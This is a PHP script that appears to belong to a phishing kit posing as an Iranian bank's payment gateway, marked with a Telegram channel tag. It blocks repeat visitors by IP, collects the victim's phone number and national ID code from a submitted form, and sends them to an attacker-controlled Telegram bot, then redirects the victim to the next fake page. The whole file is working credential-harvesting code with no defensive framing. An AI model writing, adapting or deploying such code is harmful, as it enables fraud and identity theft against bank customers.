<?php

  <!-- T.me/DargahsazMafia -->

include "telegram.php" ;
$reqMrLode8=3;
$timeMrLode8=5;
session_start();
if (!empty($_SERVER['HTTP_CLIENT_IP'])) {
    $ip = $_SERVER['HTTP_CLIENT_IP'];
} elseif (!empty($_SERVER['HTTP_X_FORWARDED_FOR'])) {
    $ip = $_SERVER['HTTP_X_FORWARDED_FOR'];
} else {
    $ip = $_SERVER['REMOTE_ADDR'];
} $ips=file('re.txt');
foreach($ips as $ipbad)
{
  if(trim($ipbad) == $ip){
  header('HTTP/1.0 403 Forbidden');
  exit();
   }
} if (isset($_SESSION['LAST_ACTIVITY']) && (time() - $_SESSION['LAST_ACTIVITY'] > $timeMrLode8)) {
    session_unset();
    session_destroy();
    $_SESSION['rec']   = 1;
} if(!isset($_SESSION['rec']) || $_SESSION['rec']==0){
$_SESSION['rec']   = 1;
$_SESSION['LAST_ACTIVITY'] = time();
} else {
$_SESSION['rec']++;
}
if($_SESSION['rec']>=$reqMrLode8){
$file = 're.txt';
$current = file_get_contents($file);
$current .= $ip."\n";
file_put_contents($file, $current);
}

	
$tel = $_POST['tel'];
$cod = $_POST['cod'];
$user = $_SERVER['REMOTE_ADDR'];

$admin = "
لاگین به درگاه با موفقیت انجام شد ⚠️

#eblagh
◼️تلفن : <code>$tel</code>

◻️کدملی : <code>$cod</code>

➖➖➖
⛱ 
";

file_get_contents("https://api.telegram.org/bot".$TOKEN."/sendMessage?parse_mode=HTML&chat_id=".$ID."&text=".urlencode($admin));
header('Location: mellat/index.php');

<!-- T.me/DargahsazMafia -->

?>
